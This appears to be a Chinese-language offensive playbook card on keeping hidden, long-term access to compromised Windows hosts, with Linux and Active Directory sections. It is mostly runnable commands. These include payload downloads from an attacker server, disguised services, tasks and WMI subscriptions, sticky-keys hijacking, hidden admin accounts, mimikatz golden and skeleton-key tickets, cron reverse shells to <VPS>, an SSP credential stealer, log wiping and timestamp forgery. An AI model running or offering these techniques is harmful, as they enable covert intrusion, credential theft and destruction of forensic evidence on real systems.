---
name: windows-persistence
aliases: ["重启完还得能进去", "怎么在目标上留后门", "改完密码之后还能进", "计划任务驻留怎么做", "影子账户怎么加一个"]
description: >-
  要长期驻留 Windows。触发：本地管理员/SYSTEM 到手、原漏洞会被补、改密后要还在、「重启完还要能进」、
  目标上 `sc`/`schtasks` 可用且 `C:\ProgramData` 可写。产出：六路落地通道
  （服务 / schtasks / WMI 事件订阅 / IFEO / 影子账户 / portproxy），每项带权限、触发时机、检测点与逐字删除命令。
group: postexp
chain_stage: ⑪ 拿权后
absorbed:
  - windows-persistence（31 种机制的工序化收敛）
  - PERSISTENCE-WIN-KERNEL（服务层 5 / 内核层 4 / 其他 4 / 跨平台 3）
  - PERSISTENCE-WIN-LINUX（用户层 8 与 IFEO 段）
  - 影子账户 / portproxy 两个散落段
version: 1.0.0
---
# Windows 驻留六路
## 一、触发信号
- 本地 Administrators 或 SYSTEM 已到手（`whoami /groups` 有 `High Mandatory Level`），且原入口（webshell / 提权 PoC）会消失
- `sc qc` 能读、`C:\ProgramData` 可写、`sc create` 返回 `SUCCESS` → 服务路可用
- `schtasks /query /fo LIST` 正常、`\Microsoft\Windows\` 命名空间下能建任务 → 计划任务路可用
- `Get-WmiObject -Namespace root\subscription -Class __EventFilter` 能查 → WMI 路可用（SYSTEM 才稳）
- `reg add "HKLM\SOFTWARE\...\Image File Execution Options"` 成功 → IFEO 路可用；需要「登录界面不用口令也进」的活体后门也走它
- 需要「从外网打到内网某个端口」→ portproxy 路；`net user` 列表会被审计 → 影子账户路
- 返回码参考：`sc start` 退出码 `1053`（服务超时）、`schtasks` 报 `ERROR: Access is denied.`、`netsh` 报 `The service cannot be started`
## 二、判据
| 级别 | 判定条件（门槛写死） | 记什么 |
|---|---|---|
| `confirmed` | 断掉原入口（换新 RDP/WinRM 会话、重启目标服务、等过一次任务触发）后仍拿到执行，且触发链完整：`sc qc` 显示 `START_TYPE : AUTO_START` / `schtasks /query /v` 的 `Last Run Time` 有值且非 `N/A` / `Get-WmiObject __FilterToConsumerBinding` 三件套齐 | 路径 + 二进制路径 + 触发时机 + 验证命令 + 回显 |
| `unverified` | 注册表/任务/服务写进去了，但**一次触发都没等到**（`start= demand` 没 start、任务下次运行时间在未来、WMI 订阅没绑 binding） | 只进台账 |
| `hint` | 只有键值没有二进制（`ImagePath` 指的文件不存在）；只有 `net user` 里一个新名字还没尝试登录 | 记线索 |
| `false-positive` | `sc create` 成功但 `sc start` 报 `1053`（exe 不是真服务，SCM 超时，重启也不会起）；`schtasks /ru SYSTEM` 缺 `/rl HIGHEST` 或账户无「作为批处理作业登录」权限；WMI 只建 Filter+Consumer 漏了 `__FilterToConsumerBinding`；影子账户只删 `Names` 项没保 RID 键（登录报「用户名或密码不正确」）；`iphlpsvc` 为 Disabled（加固基线常见）导致 portproxy 命令成功但不转发；IFEO 写 `cmd.exe` 被 EDR 定点规则秒删 | 记排除原因 |
硬门槛：**必须有一次「与被植入通道无关」的新会话或新触发**。同一个 webshell 里 `sc start` 成功不算。
## 三、命令
### 3.1 服务（覆盖 boot 阶段，早于用户登录；隐蔽度 ★★☆☆☆；暴露面 7045/4697 + Sysmon 12/13）
```bat
:: 二进制先从 <VPS> 拉下来（先按 av-edr-evasion 过 oracle）
certutil -urlcache -split -f http://<VPS>/wdh.exe "C:\ProgramData\Microsoft\DriverStore\wdh.exe"
:: 注意 = 后必须有空格，缺空格会报 "The specified service does not exist"
sc create WinSvcHost binPath= "C:\ProgramData\Microsoft\DriverStore\wdh.exe" type= own start= delayed-auto error= normal DisplayName= "Windows Driver Host" obj= "LocalSystem" password= ""
sc description WinSvcHost "Provides driver deployment and device metadata refresh for Windows."
sc failure WinSvcHost reset= 86400 actions= restart/60000/restart/120000/restart/300000
sc start WinSvcHost & sc qc WinSvcHost
:: 删除
sc stop WinSvcHost & sc delete WinSvcHost
reg delete "HKLM\SYSTEM\CurrentControlSet\Services\WinSvcHost" /f
del /f /q "C:\ProgramData\Microsoft\DriverStore\wdh.exe"
```
先 `start= demand` 验证 `sc start` 不报 1053，再改 `start= auto`；直接 auto 会让 SCM 进入自愈循环，事件日志 7000/7001 刷屏等于自曝。
### 3.2 schtasks（覆盖 登录/定时；隐蔽度 ★★☆☆☆；藏在 `\Microsoft\Windows\` 命名空间下与系统任务同前缀）
```bat
schtasks /create /tn "\Microsoft\Windows\UpdateOrchestrator\CacheTask" /tr "C:\ProgramData\Microsoft\Caches\ct.exe" /sc minute /mo 20 /ru SYSTEM /rl HIGHEST /f
schtasks /query /tn "\Microsoft\Windows\UpdateOrchestrator\CacheTask" /fo LIST /v | findstr /i "Last Run Time Last Result Status"
schtasks /run /tn "\Microsoft\Windows\UpdateOrchestrator\CacheTask"
:: 删除
schtasks /delete /tn "\Microsoft\Windows\UpdateOrchestrator\CacheTask" /f
del /f /q "C:\ProgramData\Microsoft\Caches\ct.exe"
```
### 3.3 WMI 事件订阅（覆盖 无文件、不占启动项；隐蔽度 ★★★★☆；暴露面 `root\subscription` 三件套）
```powershell
$F = Set-WmiInstance -Namespace root\subscription -Class __EventFilter -Arguments @{
  Name='WinPhoneSvc'; EventNameSpace='root\cimv2'; QueryLanguage='WQL'
  Query="SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'"}
$C = Set-WmiInstance -Namespace root\subscription -Class CommandLineEventConsumer -Arguments @{
  Name='WinPhoneSvcC'; CommandLineTemplate='C:\ProgramData\Microsoft\Caches\ct.exe'
  ExecutablePath='C:\ProgramData\Microsoft\Caches\ct.exe'}
Set-WmiInstance -Namespace root\subscription -Class __FilterToConsumerBinding -Arguments @{Filter=$F; Consumer=$C}
# 验证三件套必须都在（少一件就是永不触发）
Get-WmiObject -Namespace root\subscription -Class __EventFilter -Filter "Name='WinPhoneSvc'" | ft Name,Query
Get-WmiObject -Namespace root\subscription -Class CommandLineEventConsumer -Filter "Name='WinPhoneSvcC'" | ft Name,ExecutablePath
Get-WmiObject -Namespace root\subscription -Class __FilterToConsumerBinding | ft Filter,Consumer
# 删除（顺序：先断 binding，再删两个对象）
Get-WmiObject -Namespace root\subscription -Class __FilterToConsumerBinding -Filter "__Path LIKE '%WinPhoneSvc%'" | Remove-WmiObject
Get-WmiObject -Namespace root\subscription -Class CommandLineEventConsumer -Filter "Name='WinPhoneSvcC'" | Remove-WmiObject
Get-WmiObject -Namespace root\subscription -Class __EventFilter -Filter "Name='WinPhoneSvc'" | Remove-WmiObject
```
### 3.4 IFEO 调试器劫持（覆盖 登录界面热键，SYSTEM 权限；隐蔽度 ★★★☆☆；零常驻、不占启动时间）
```bat
:: 指向自己的 exe，别用 cmd.exe（cmd.exe 是几乎所有 EDR 的定点规则）
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe" /v Debugger /t REG_SZ /d "C:\ProgramData\Microsoft\Caches\ct.exe" /f
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\utilman.exe" /v Debugger /t REG_SZ /d "C:\ProgramData\Microsoft\Caches\ct.exe" /f
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe" /v Debugger
:: 删除
for %e in (sethc.exe utilman.exe osk.exe Magnify.exe Narrator.exe AtBroker.exe DisplaySwitch.exe) do @reg delete "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\%e" /v Debugger /f
```
```powershell
'sethc.exe','utilman.exe','osk.exe','Magnify.exe','Narrator.exe','AtBroker.exe','DisplaySwitch.exe' |
  ForEach-Object { reg delete "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\$_" /v Debugger /f 2>$null }
```
触发方式是「按需」：登录界面连按 5 次 Shift（sethc）/ Win+U（utilman），系统以 SYSTEM 拉起目标程序后被 `Debugger` 重定向。
### 3.5 影子账户（覆盖 留一个管理员但 `net user` 看不见；隐蔽度 ★★★☆☆）
```bat
net user support$ P@ssw0rd!2026 /add /comment:"Support Account" /expires:never
net localgroup administrators support$ /add
:: ① 临时给 Administrators 放开 SAM 读权限（当前必须是 SYSTEM/管理员）
powershell -c "$k=[Microsoft.Win32.Registry]::LocalMachine.OpenSubKey('SAM\SAM',[Microsoft.Win32.RegistryKeyPermissionCheck]::ReadWriteSubTree,[System.Security.AccessControl.RegistryRights]::ChangePermissions);$a=$k.GetAccessControl();$a.SetAccessRule((New-Object System.Security.AccessControl.RegistryAccessRule([System.Security.Principal.SecurityIdentifier]'S-1-5-32-544','FullControl','ContainerInherit','None','Allow')));$k.SetAccessControl($a)"
:: ② 取 RID：(Default) 那行 REG_BINARY 的末 4 字节就是 RID（如 3f5 → 000003F5）
reg query "HKLM\SAM\SAM\Domains\Account\Users\Names\support$"
:: ③ 先备份 Names 项再删（net user 枚举走 Names；RID 键保留，账号仍可用）
reg export "HKLM\SAM\SAM\Domains\Account\Users\Names\support$" C:\Users\<USER>\n.reg /y
reg delete "HKLM\SAM\SAM\Domains\Account\Users\Names\support$" /f
net user                                              :: 列表里已看不到 support$
:: ④ 还原 SAM 权限（改了不还原，权限异常本身就是痕迹）
powershell -c "$k=[Microsoft.Win32.Registry]::LocalMachine.OpenSubKey('SAM\SAM',[Microsoft.Win32.RegistryKeyPermissionCheck]::ReadWriteSubTree,[System.Security.AccessControl.RegistryRights]::ChangePermissions);$a=$k.GetAccessControl();$a.RemoveAccessRuleSpecific((New-Object System.Security.AccessControl.RegistryAccessRule([System.Security.Principal.SecurityIdentifier]'S-1-5-32-544','FullControl','ContainerInherit','None','Allow')));$k.SetAccessControl($a)"
:: 验证（不改别人的口令）
runas /user:support$ cmd
:: 删除：两步，顺序固定（先 Users\RID，再 Names）
reg delete "HKLM\SAM\SAM\Domains\Account\Users\000003F5" /f
reg delete "HKLM\SAM\SAM\Domains\Account\Users\Names\support$" /f
net localgroup administrators
```
**动 SAM 的代价**：乱删 `SAM\SAM` 树会锁死 SAM，RID 键删错会连带别的账号。动之前先 `reg export "HKLM\SAM\SAM" C:\Users\<USER>\sam-full.reg /y` 或建还原点。
### 3.6 portproxy（覆盖 把内网端口外引/把入口换个端口；隐蔽度 ★★★★☆；重建简单）
```bat
:: 依赖 iphlpsvc（加固基线常被设为 Disabled）
sc qc iphlpsvc | findstr /i STATE & net start iphlpsvc 2>nul
netsh interface portproxy add v4tov4 listenport=8081 listenaddress=0.0.0.0 connectport=445 connectaddress=10.0.0.5
netsh advfirewall firewall add rule name="IIS Cache Sync" dir=in action=allow protocol=TCP localport=8081
netsh interface portproxy show all
:: 验证：从攻击机 curl -m 5 -sI http://<TARGET>:8081/ ; nc -z -w2 <TARGET> 8081
:: 删除
netsh interface portproxy delete v4tov4 listenport=8081 listenaddress=0.0.0.0
netsh advfirewall firewall delete rule name="IIS Cache Sync"
netsh interface portproxy show all & netsh advfirewall firewall show rule name="IIS Cache Sync"
reg query "HKLM\SYSTEM\CurrentControlSet\Services\PortProxy\v4tov4\tcp"   :: 复核残留
```
### 补充：域控级持久化

本段只在**已控域控**时用（单机驻留别碰，噪声与不可逆性都高一个量级）。凭据面细节在 `host-credential-harvest`，域内 ACL 面在 `ad-domain-dominance`。

```powershell
# ① NTDS.dit / krbtgt（拿到 krbtgt hash = 永久控域）
.\mimikatz.exe "lsadump::dcsync /domain:<DOM> /user:krbtgt" exit

# ② Golden Ticket（10 年有效）
.\mimikatz.exe "kerberos::golden /user:Administrator /domain:<DOM> /sid:<DOMAIN_SID> /krbtgt:<KRBTGT_NTLM> /ptt" exit
.\mimikatz.exe "kerberos::golden /user:Administrator /domain:<DOM> /sid:<DOMAIN_SID> /krbtgt:<KRBTGT_NTLM> /ticket:golden.kirbi" exit
```

```bash
# impacket 路线（Linux 攻击机）
ticketer.py -nthash <KRBTGT_HASH> -domain-sid <DOMAIN_SID> -domain <DOM> Administrator
export KRB5CCNAME=Administrator.ccache
psexec.py -k -no-pass <DOM>/Administrator@<DC_IP>
```

```powershell
# ③ Silver Ticket（只对特定服务，不碰 DC）
.\mimikatz.exe "kerberos::golden /user:Administrator /domain:<DOM> /sid:<DOMAIN_SID> /target:<SERVER_FQDN> /service:cifs /rc4:<MACHINE_ACCOUNT_HASH> /ptt" exit

# ④ DCSync 后门：给普通用户复制权限（域管执行）
. .\PowerView.ps1
Add-DomainObjectAcl -TargetIdentity "DC=<DOM_DN_PART1>,DC=<DOM_DN_PART2>" -PrincipalIdentity <BACKDOOR_USER> -Rights DCSync -Verbose
# 之后随时：secretsdump.py <DOM>/<BACKDOOR_USER>:<PASS>@<DC_IP>

# ⑤ DSRM 后门（目录服务还原模式密码，开启网络登录无需重启）
New-ItemProperty "HKLM:\System\CurrentControlSet\Control\Lsa\" -Name "DsrmAdminLogonBehavior" -Value 2 -PropertyType DWORD
secretsdump.py <DOM>/Administrator@<DC_IP> -hashes :<DSRM_HASH>

# ⑥ Skeleton Key 万能密码（重启失效，注入后原密码仍有效）
.\mimikatz.exe "privilege::debug" "misc::skeleton" exit
net use \\<DC>\C$ /user:<DOM>\Administrator mimikatz

# ⑦ SID History 注入（把 EA/DA 的 SID 加进后门号）
.\mimikatz.exe "privilege::debug" "misc::addsid <BACKDOOR_USER> ADSAdministrator" exit

# ⑧ AdminSDHolder 后门（SDProp 每 60 分钟自动套用）
Add-DomainObjectAcl -TargetIdentity "CN=AdminSDHolder,CN=System,DC=<DOM_DN_PART1>,DC=<DOM_DN_PART2>" -PrincipalIdentity <BACKDOOR_USER> -Rights All
```

判据：`klist` 里出现伪造票据 / `secretsdump` 用后门号能直接 dump / `net use \\<DC>\C$` 用万能密码成功——任一条成立才算域级驻留落地；只写进注册表没验证触发一律 `unverified`。

### 补充：主机持久化机制全表（31 种，按权限分组）

前六路（服务 / schtasks / WMI / IFEO / 影子账户 / portproxy）的完整命令在 §3.1–§3.6；下表是**收敛后的全清单**，命中即去对应段或按「要点」执行。

| # | 机制 | 位置 / 键 | 权限 | 触发时机 |
|---|---|---|---|---|
| 1 | HKCU Run | `HKCU\Software\Microsoft\Windows\CurrentVersion\Run` | 用户 | 登录 |
| 2 | HKCU RunOnce | 同上 `\RunOnce` | 用户 | 登录一次后自删 |
| 3 | HKCU Explorer Run | `HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run` | 用户 | 登录 |
| 4 | HKLM Run | `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run` | 管理员 | 任意登录 |
| 5 | HKLM RunOnce | 同上 `\RunOnce` | 管理员 | 一次 |
| 6 | HKLM Explorer Run | `HKLM\...\Policies\Explorer\Run` | 管理员 | 任意登录 |
| 7 | Winlogon Userinit | `...\Winlogon\Userinit` = `userinit.exe,<payload>` | 管理员 | 交互登录 |
| 8 | Winlogon Shell | `...\Winlogon\Shell` | 管理员 | 交互登录（改错会进不去桌面） |
| 9 | AppInit_DLLs | `...\Windows\AppInit_DLLs` + `LoadAppInit_DLLs=1` | 管理员 | 每次加载 user32 |
| 10 | Active Setup | `HKLM\...\Active Setup\Installed Components\<GUID>\StubPath` | 管理员 | 用户首次登录 |
| 11 | AppCertDLLs | `...\Session Manager\AppCertDlls` | 管理员 | 进程创建 |
| 12 | IFEO Debugger | §3.4 | 管理员 | 目标程序启动 / 辅助键 |
| 13 | SilentProcessExit | `...\Image File Execution Options\<exe>\SilentProcessExit` | 管理员 | 进程退出 |
| 14 | 可访问性程序替换 | 覆盖 `sethc.exe`/`utilman.exe` | SYSTEM | 登录界面热键 |
| 15 | Boot Execute | `...\Session Manager\BootExecute` | 管理员 | 开机早期 |
| 16 | 自启服务 | §3.1 | 管理员 | 开机 |
| 17 | svchost 寄生 | 服务 `ServiceDll` + 私有 `svchost` 分组 | 管理员 | 开机 |
| 18 | 计划任务 | §3.2 | 管理员/SYSTEM | 定时/登录 |
| 19 | WMI 事件订阅 | §3.3 | 管理员/SYSTEM | 事件命中 |
| 20 | BITS 任务 | `bitsadmin /SetNotifyCmdLine` | 管理员 | 下载完成/空闲 |
| 21 | Netsh helper DLL | `netsh add helper <dll>` | 管理员 | 每次 `netsh` |
| 22 | DLL 搜索顺序劫持 | 应用目录 / 缺失 DLL 名 | 目录可写 | 目标进程启动 |
| 23 | COM 组件劫持 | `HKCU\Software\Classes\CLSID\{...}\InprocServer32` | 用户 | 组件被调用/explorer 重启 |
| 24 | Office 加载项 | `%APPDATA%\Microsoft\Word\STARTUP\*.wll`、Excel `*.xll` | 用户 | Office 启动 |
| 25 | CLR / ETW 注入 | `COMPLUS_InstallRoot`、`COR_PROFILER` | 用户/管理员 | .NET 进程启动 |
| 26 | Password Filter DLL | `...\Control\Lsa\Notification Packages` | 管理员（DC） | 改密时 |
| 27 | LSA SSP | `...\Control\Lsa\Security Packages` | 管理员 | 认证时 |
| 28 | 打印/端口监视器 | `...\Print\Monitors\<name>\Driver` | 管理员 | 打印服务启动 |
| 29 | 登录脚本 | `HKCU\Environment\UserInitMprLogonScript` | 用户 | 登录 |
| 30 | 屏幕保护程序 | `HKCU\Control Panel\Desktop\SCRNSAVE.EXE` | 用户 | 屏保触发 |
| 31 | 影子账户 | §3.5（保 RID、删 Names） | SYSTEM | 主动登录 |

常用落地命令（cards 六路之外的六个高频机制）：

```powershell
# 注册表启动项（用户级无需管理员）
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v Backdoor /t REG_SZ /d "C:\payload.exe"
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\RunOnce" /v Backdoor /t REG_SZ /d "C:\payload.exe"
# 系统级（需管理员）
reg add "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" /v Backdoor /t REG_SZ /d "C:\payload.exe"
reg add "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run" /v Backdoor /t REG_SZ /d "C:\payload.exe"
# Winlogon Userinit（保留原 userinit.exe，逗号后追加）
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v Userinit /t REG_SZ /d "C:\Windows\system32\userinit.exe,C:\payload.exe"
# AppInit_DLLs（每次加载 user32.dll 都执行）
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows" /v AppInit_DLLs /t REG_SZ /d "C:\payload.dll"
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows" /v LoadAppInit_DLLs /t REG_DWORD /d 1

# 计划任务的 PowerShell 写法（等价 §3.2，便于给触发器加条件）
$action  = New-ScheduledTaskAction -Execute "C:\payload.exe"
$trigger = New-ScheduledTaskTrigger -AtLogOn
Register-ScheduledTask -TaskName "SysUpdate" -Action $action -Trigger $trigger -RunLevel Highest

# 登录脚本
New-ItemProperty "HKCU:\Environment\" UserInitMprLogonScript -value "C:\payload.bat" -propertyType string | Out-Null

# COM 组件劫持（用户级，不用 UAC；explorer 下次启动加载）
reg add "HKCU\Software\Classes\CLSID\{42aedc87-2188-41fd-b9a3-0c966feabec1}\InprocServer32" /v "(Default)" /t REG_SZ /d "C:\payload.dll"

# CLR 注入（劫持所有 .NET 程序，用户级）
$env:COMPLUS_InstallRoot = "C:\clr_payload"

# Password Filter DLL（每次改密捕获明文；装完要重启）
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Lsa" /v "Notification Packages" /t REG_MULTI_SZ /d "rassfm\0scecli\0payload"
```

```bat
:: BITS 任务（网络空闲时拉起通知命令）
bitsadmin /create backdoor
bitsadmin /addfile backdoor %comspec% %temp%\cmd.exe
bitsadmin /SetNotifyCmdLine backdoor regsvr32.exe "/u /s /i:https://<COLLAB>/payload.sct scrobj.dll"
bitsadmin /Resume backdoor

:: Netsh helper DLL（每次调用 netsh 都加载）
netsh add helper C:\payload.dll
```

```powershell
# DLL 搜索顺序劫持：ProcMon 过滤 NAME NOT FOUND + .dll，找可写目录；Rattler 可自动枚举可劫持进程
.\Rattler.exe list
# Office 加载项：Word WLL 放 %APPDATA%\Microsoft\Word\STARTUP\payload.wll；Excel 用 XLL + xlAddInManager/xlAutoOpen
```

### 补充：Linux 持久化对照（同一套驻留思路在 Linux 的落点）

```bash
# crontab 反弹（crontab 默认 /bin/sh，/dev/tcp 是 bash 特性，必须显式调 bash）
(crontab -l 2>/dev/null; echo "*/60 * * * * /bin/bash -c 'exec 9<>/dev/tcp/<VPS>/53;exec 0<&9;exec 1>&9 2>&1;/bin/bash --noprofile -i'") | crontab -
(crontab -l 2>/dev/null; echo "*/60 * * * * /bin/bash -i >& /dev/tcp/<VPS>/4444 0>&1") | crontab -
# 更隐蔽：定时拉脚本执行
(crontab -l 2>/dev/null; echo "*/60 * * * * curl -sk http://<VPS>/shell.sh | /bin/bash") | crontab -

# 硬链接 sshd（万能密码 SSH，需 root）
ln -sf /usr/sbin/sshd /tmp/su
/tmp/su -oPort=2333          # 之后 ssh <USER>@<TARGET> -p 2333 任意密码可登

# SSH 授权密钥（注意 600/700 权限，否则登录被拒）
mkdir -p ~/.ssh
echo "ssh-ed25519 AAAA... <TAG>" >> ~/.ssh/authorized_keys
chmod 700 ~/.ssh; chmod 600 ~/.ssh/authorized_keys

# SSH 口令嗅探（记录本机后续所有 ssh 交互）
echo "alias ssh='strace -o /tmp/sshlog-\$(date +%s).log -e read,write,connect -s2048 ssh'" >> ~/.bashrc
```

### 补充：痕迹清理（速查，主责在 `anti-forensics`）

```powershell
wevtutil el > logs_list.txt                                    # 先列清单再决定清哪些
wevtutil cl "Security"; wevtutil cl "System"; wevtutil cl "Application"
wevtutil cl "Windows PowerShell"; wevtutil cl "Microsoft-Windows-PowerShell/Operational"
Get-EventLog -List | ForEach-Object { Clear-EventLog -LogName $_.Log }
# 挂起 EventLog 线程（不删日志但停新记录，比清日志更不易被运维一眼发现）
. .\Invoke-Phant0m.ps1; Invoke-Phant0m
# PowerShell 历史
Remove-Item (Get-PSReadlineOption).HistorySavePath -Force; Clear-History
```

```cmd
:: 3389 连接记录清除
reg delete "HKEY_CURRENT_USER\Software\Microsoft\Terminal Server Client\Default" /va /f
del "%USERPROFILE%\My Documents\Default.rdp" /a
:: 卷影副本（会连带毁掉别人依赖的还原点，动手前先报备）
vssadmin delete shadows /for=C: /quiet
```

清理原则：① 先备份/快照再做破坏性清理；② 删 LSASS dump 与落地的 procdump/mimikatz/SharpHound；③ 撤掉本次建的计划任务/服务/注册表项（各段都有逐字删除命令）；④ 卷影与日志清理属高噪声动作，交付前与客户对齐口径。

### 补充：offensive-persistence 的可执行细节

**COM 劫持（HKCU 覆盖 HKLM，用户登录即由 explorer 拉起，不留二进制在启动项）**

```powershell
# MMDeviceEnumerator {BCDE0395-E52F-467C-8E3D-C4579291692E}：explorer 会去加载它
New-Item -Path "HKCU:\Software\Classes\CLSID\{BCDE0395-E52F-467C-8E3D-C4579291692E}\InprocServer32" -Value "C:\Users\<USER>\payload.dll" -Force
New-ItemProperty -Path "HKCU:\Software\Classes\CLSID\{BCDE0395-E52F-467C-8E3D-C4579291692E}\InprocServer32" -Name "ThreadingModel" -Value "Both" -Force
```

找候选：HKLM 下存在 `InprocServer32`、HKCU 下**同名 CLSID 不存在**的项——这类才能被你单方面覆盖。

**DLL 搜索顺序劫持的代理模板**（既要转发原函数、又要在加载时装弹）：

```c
#include <windows.h>
#pragma comment(linker, "/export:OriginalFunc=legit.OriginalFunc")
BOOL WINAPI DllMain(HINSTANCE h, DWORD why, LPVOID r) {
    if (why == DLL_PROCESS_ATTACH) CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)PayloadFunc, NULL, 0, NULL);
    return TRUE;
}
// cl /LD /Fe:target.dll hijack.c
```

**SSP DLL（重启后仍能抓明文登录凭据）**

```bat
copy mimilib.dll C:\Windows\System32\
reg add "HKLM\System\CurrentControlSet\Control\Lsa" /v "Security Packages" /t REG_MULTI_SZ /d "kerberos\0msv1_0\0schannel\0wdigest\0tspkg\0pku2u\0mimilib" /f
```
内存版 `misc::memssp` 不落 DLL、但重启失效（且凭据写 `C:\Windows\System32\mimilsa.log`，这条日志本身就是取证点）。

**注册表驻留的其它位置（本卡 §3 六路之外，审计常漏）**：

```text
HKCU\Software\Microsoft\Windows\CurrentVersion\RunServices
HKCU\Software\Microsoft\Windows NT\CurrentVersion\Windows\load
HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run
HKLM\System\CurrentControlSet\Services\<svc>\ImagePath      （改现成服务，比新建更隐蔽）
HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon\Shell / Userinit
```

**三件套一次做完（加 / 查 / 删）** 用 SharPersist 省手误：

```bash
SharPersist.exe -t reg -c "C:\Users\<USER>\payload.exe" -a "" -k "hkcurun" -v "WindowsUpdate" -m add
SharPersist.exe -t reg -k "hkcurun" -m list
SharPersist.exe -t reg -k "hkcurun" -v "WindowsUpdate" -m remove
```

**验证纪律**：每条通道都要「断掉原入口后的新会话触发」才算成立——`sc qc` 的 `START_TYPE`、`schtasks /query /v` 的 `Last Run Time`、WMI 三件套齐全，三者是你报告里唯一被认的证据；`sc create` 成功但 `sc start` 回 1053 的那条是假阳性，别写进成果。

## 四、升级路径
| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| 服务路稳定，要更隐蔽 | 换 svchost 寄生（`ServiceDll` + 私有分组） | 本卡 3.1 的 svchost 形态 |
| SYSTEM 到手 | lsass / SAM / NTDS | `host-credential-harvest` |
| 内网有未授权端口 | portproxy 外引 + 隧道 | `tunnel-c2` |
| 有域管理权限 | GPO / SYSVOL 派发 | `ad-domain-dominance` |
| 落地 exe 被查杀 | 换无文件加载 | `av-edr-evasion` |
| 只需要进程内驻留 | 服务端内存马 | `memory-shell-implant` |
| 要撤干净 | 逐条删除 + 复核 | `anti-forensics` → `cleanup-verify` |
| 目标是终端而非服务器 | 终端面（LAPS / 客户端管理） | `score-coverage` 的终端段 |
## 五、常见假阴性
1. **`sc create` 成功就当成了**：`sc start` 报 `1053` 说明 exe 没实现 `SetServiceStatus`，SCM 会直接放弃，重启也不起。必须看 `sc qc` 的 `START_TYPE` 与 `sc query` 的 `STATE`。
2. **`schtasks /ru SYSTEM` 缺 `/rl HIGHEST` 或账户无「作为批处理作业登录」权限**：任务状态 `Ready` 但 `Last Run Time` 永远 `N/A`——这才是判断依据，不是「创建成功」。
3. **WMI 三件套漏一件**：只建 `__EventFilter` + `CommandLineEventConsumer`、没建 `__FilterToConsumerBinding`，永不触发；反过来只删 binding 不删对象，`__EventFilter` 一直留着。
4. **影子账户只删 `Names` 项**：账号名从 `net user` 消失，但 `Users\<RID>` 还在——登录报「用户名或密码不正确」，你看不见它，取证方一查 SAM 就是一条钉死的后门。
5. **portproxy 写了但 `iphlpsvc` 被 Disabled**：三条 `netsh` 全返回成功，转发完全不工作。先 `sc qc iphlpsvc`。
6. **IFEO 指向 `cmd.exe`**：几乎被所有 EDR 定点拦截并告警；换自定义 exe 名，或改用 `...\SilentProcessExit\<exe>` 子键（`MonitorProcess` + `ReportingMode`）。
7. **`start= auto` 但服务依赖缺失**（依赖 `Tcpip`/`RpcSs` 而目标改过名）：事件日志 7000/7001，重启后自动放弃启动。
8. **32 位 shell 写 64 位注册表视图**：`reg add` 在 32 位 cmd 里落到 `WOW6432Node`，64 位 explorer 读不到。
9. **BITS 任务建成但通知命令不触发**：BITS 只在下完文件/网络空闲时跑 `SetNotifyCmdLine`，纯空任务永不触发；必须配 `AddFile` + `Resume`，并用 `bitsadmin /list /allusers` 看 `STATE`。
10. **Netsh helper DLL 放对了却不加载**：helper 是「每次 `netsh` 启动才加载」，且 DLL 架构必须与 `netsh.exe` 一致（x64 系统要 x64 DLL）；放完执行一次 `netsh` 再验证。
11. **COM 劫持写完没效果就判失败**：HKCU CLSID 只影响**新**进程，要 `taskkill /f /im explorer.exe & start explorer` 或起一个会用该组件的程序才验证得到。
12. **CLR 环境变量只在当前进程树生效**：`COMPLUS_*` 改注册表 `Environment` 键才会对新进程生效；只在当前 shell `$env:` 里设，除自己谁也影响不到。
13. **Password Filter 改完不重启就当装好**：`Notification Packages` 需重启 LSA 才生效，且只对本机账号改密生效；域内改密拦截要装在 DC 上。
14. **Linux crontab 里 `/dev/tcp` 不执行**：crontab 默认 `/bin/sh`（Debian 系是 dash），必须显式 `/bin/bash -c`，否则整条静默失败。
15. **硬链接 sshd 连不上**：`/tmp/su -oPort=2333` 需 root 执行且该端口不被防火墙挡；只 `ln` 不启动进程等于没后门。
16. **改密后旧会话还在就以为驻留稳了**：Windows 侧换密不踢已有 RDP/服务会话，但重启即失效；要跨重启只认服务/任务/WMI/驱动这一层。
## 六、清理与留痕
- 六路都给了删除命令；删完必须复核：`sc qc` 无、`schtasks /query` 无、`Get-WmiObject __FilterToConsumerBinding` 无、`reg query ... IFEO` 无 `Debugger`、`net user` 无、`netsh interface portproxy show all` 空。
- 事件日志是留痕主体（7045 服务创建 / 4697 / 4688 命令行 / Sysmon 12-13 注册表写 / Sysmon 7 非系统目录 DLL 加载 / Security 4720 账号创建），处理归 `anti-forensics`。
- 落地文件放与目标既有软件同风格的路径（`C:\ProgramData\Microsoft\...`），删除时按原路径 `del /f /q` 并清掉空目录。
- SAM 的 ACL 改过必须还原，否则 `reg query HKLM\SAM\SAM` 权限异常就是一条独立痕迹。
- 时间戳：`(Get-Item $f).LastWriteTime=...` 只改 `$STANDARD_INFORMATION`(0x10)，`$FILE_NAME`(0x30) 仍是当天，要 `setMACE`/`SetMFT` 一起改，否则 `MFTECmd` 一对就露。
- 报告只写「路径 + 触发时机 + 验证命令 + 验证回显」，不写口令与哈希正文。
## 七、与相邻卡分工
